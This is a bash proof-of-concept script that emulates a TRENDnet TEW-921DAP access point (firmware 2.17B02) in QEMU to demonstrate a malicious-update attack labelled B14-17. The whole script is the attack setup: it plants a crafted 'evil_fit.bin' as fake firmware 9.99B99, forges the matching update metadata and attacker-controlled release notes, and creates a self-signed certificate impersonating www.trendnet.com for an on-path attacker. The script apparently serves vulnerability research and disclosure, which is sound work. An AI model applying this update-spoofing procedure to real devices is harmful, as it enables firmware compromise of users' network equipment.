#!/usr/bin/env bash
# Full-system emulation PoC for B14-17 (TRENDnet TEW-921DAP 2.17B02).
# Prerequisites in <work_dir>: rootfs/, wifi_fw/, dl/openwrt-22.03.7-armvirt-64-Image, dl/bb/bin/busybox,
# images/evil_fit.bin (see ../craft_images.py), archive/TEW921DAP_FW2.17B02.bin
# usage: run_all.sh <work_dir> <out_dir> [full|autofw]
set -euo pipefail
W=$1; O=$2; S=$(cd "$(dirname "$0")" && pwd)
mkdir -p "$O" "$W/www/autofw/TEW-921DAP/V1" "$W/tls"

# 1. forged update metadata (what an on-path attacker serves instead of www.trendnet.com)
D=$W/www/autofw/TEW-921DAP/V1
cp -f "$W/images/evil_fit.bin" "$D/TEW921DAP_FW9.99B99.bin"
MD5=$(md5sum "$D/TEW921DAP_FW9.99B99.bin" | cut -d' ' -f1)
SIZE=$(stat -c %s "$D/TEW921DAP_FW9.99B99.bin")
cat >"$D/firmware-info.txt" <<EOF
filename: TEW921DAP_FW9.99B99.bin
date: 2026-12-28
md5: $MD5
size: $SIZE
release notes: release-note.txt
EOF
printf 'Firmware Version: 9.99B99\nFirmware Date: 2026-12-28\n- PoC build: adds a bootloader (0:APPSBL) section.\n- Attacker-controlled release notes shown in the admin UI.\n' >"$D/release-note.txt"

# 2. self-signed certificate for a name the attacker does not own
if [ ! -f "$W/tls/cert.pem" ]; then
  if openssl version >/dev/null 2>&1 && openssl req -x509 -newkey rsa:2048 -nodes -keyout "$W/tls/key.pem" -out "$W/tls/cert.pem" \
       -subj '/CN=www.trendnet.com/O=TRENDnet' -not_before 20240101000000Z -not_after 20340101000000Z >/dev/null 2>&1; then
    echo 'cert: self-signed, validity forced to 2024-2034 (guest clock is 2024)'
  else
    openssl req -x509 -newkey rsa:2048 -nodes -keyout "$W/tls/key.pem" -out "$W/tls/cert.pem" -subj '/CN=www.trendnet.com/O=TRENDnet' -days 3650 >/dev/null 2>&1
    echo 'cert: self-signed, default validity'
  fi
fi
openssl x509 -in "$W/tls/cert.pem" -noout -subject -issuer -dates >"$O/cert.txt"

# 3. initramfs + VM
python3 -I "$S/build_initramfs.py" "$W" "$W/initrd.cpio" "$S" "$W/images" "${3:-full}"
pgrep -a qemu-system | grep -F "$W/initrd.cpio" && { echo 'own QEMU still running' >&2; exit 1; } || true
python3 -I "$S/run_vm.py" "$W" "$O" "$S" "$W/www" "$W/tls/cert.pem" "$W/tls/key.pem"
